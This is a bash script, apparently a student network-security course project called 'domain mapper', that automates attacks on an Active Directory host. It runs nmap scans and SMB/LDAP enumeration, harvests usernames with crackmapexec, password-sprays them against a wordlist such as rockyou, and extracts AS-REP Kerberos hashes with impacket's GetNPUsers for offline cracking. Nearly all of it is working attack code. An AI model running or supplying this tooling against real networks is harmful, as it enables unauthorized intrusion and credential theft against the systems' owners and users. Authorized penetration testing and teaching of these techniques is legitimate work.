#!/bin/bash

# -----------------------------
# author: Kosay Riahi
# id: 326299146
# course: network security ZX305
# project: domain mapper
# unit : Peres-1024
# my student Code :s20
# -----------------------------

timestamp=$(date +%s)
mkdir -p domain_mapper_output
out="domain_mapper_output/output_${timestamp}.txt"

echo "enter target ip:"
read target

echo "enter domain name (if any):"
read domain

echo "enter username (for AD login, optional):"
read ad_user

echo "enter password (for AD login, optional):"
read -s ad_pass

echo "enter path to password list:"
read pass_list
pass_list=${pass_list:-/usr/share/wordlists/rockyou.txt}

check_tool() {
    if ! command -v "$1" &>/dev/null; then
        echo "ERROR: $1 not found. Exiting." | tee -a "$out"
        exit 1
    fi
}

for tool in nmap crackmapexec enum4linux python3 enscript ps2pdf; do
    check_tool "$tool"
done

run_scan() {
    while true; do
        echo "choose scanning level:"
        echo "0 - skip, 1 - basic, 2 - intermediate, 3 - advanced"
        read scan_level
        [[ "$scan_level" =~ ^[0-3]$ ]] && break
    done

    if [[ "$scan_level" -eq 1 ]]; then
        nmap -Pn "$target" | tee -a "$out"
    elif [[ "$scan_level" -eq 2 ]]; then
        nmap -sS "$target" | tee -a "$out"
    elif [[ "$scan_level" -eq 3 ]]; then
        nmap -A -p- "$target" | tee -a "$out"
    fi
}

run_enum() {
    while true; do
        echo "choose enumeration level:"
        echo "0 - skip, 1 - basic, 2 - intermediate, 3 - advanced"
        read enum_level
        [[ "$enum_level" =~ ^[0-3]$ ]] && break
    done

    if [[ "$enum_level" -eq 1 ]]; then
        nmap -sV "$target" | tee -a "$out"
    elif [[ "$enum_level" -eq 2 ]]; then
        enum4linux -a "$target" | tee -a "$out"
        nmap --script smb-enum-shares "$target" | tee -a "$out"
        nmap --script smb-os-discovery "$target" | tee -a "$out"
        nmap --script ldap-search "$target" | tee -a "$out"
        if [[ -n "$ad_user" && -n "$ad_pass" ]]; then
            crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" --users --groups --shares --pass-pol | tee -a "$out"
        fi
    elif [[ "$enum_level" -eq 3 ]]; then
        if [[ -n "$ad_user" && -n "$ad_pass" ]]; then
            crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" --users --groups --shares --pass-pol --disabled --never-expired --admin-list | tee -a "$out"
            crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" --users | grep -E "^\s*\[\+\]\s" | awk '{print $NF}' > usernames.txt 2>/dev/null
        else
            echo "missing AD credentials, skipping advanced enumeration." | tee -a "$out"
        fi
    fi
}

run_exploit() {
    while true; do
        echo "choose exploitation level:"
        echo "0 - skip, 1 - basic, 2 - intermediate, 3 - advanced"
        read exploit_level
        [[ "$exploit_level" =~ ^[0-3]$ ]] && break
    done

    if [[ "$exploit_level" -eq 1 ]]; then
        nmap --script vuln "$target" | tee -a "$out"
    elif [[ "$exploit_level" -eq 2 ]]; then
        if [[ -f usernames.txt ]]; then
            crackmapexec smb "$target" -u usernames.txt -p "$pass_list" | tee -a "$out"
        else
            echo "usernames.txt not found. Skipping password spraying." | tee -a "$out"
        fi
    elif [[ "$exploit_level" -eq 3 ]]; then
        if [[ -f usernames.txt && -n "$domain" ]]; then
            python3 /usr/share/doc/python3-impacket/examples/GetNPUsers.py "$domain"/ -usersfile usernames.txt -no-pass -format john -outputfile "domain_mapper_output/kerberos_hashes_${timestamp}.txt" | tee -a "$out"
        else
            echo "missing domain or usernames.txt. skipping kerberos extraction." | tee -a "$out"
        fi
    fi
}

run_scan
run_enum
run_exploit

enscript "$out" -o - | ps2pdf - "${out%.txt}.pdf"
echo "done. all output saved to: $out and converted to PDF."
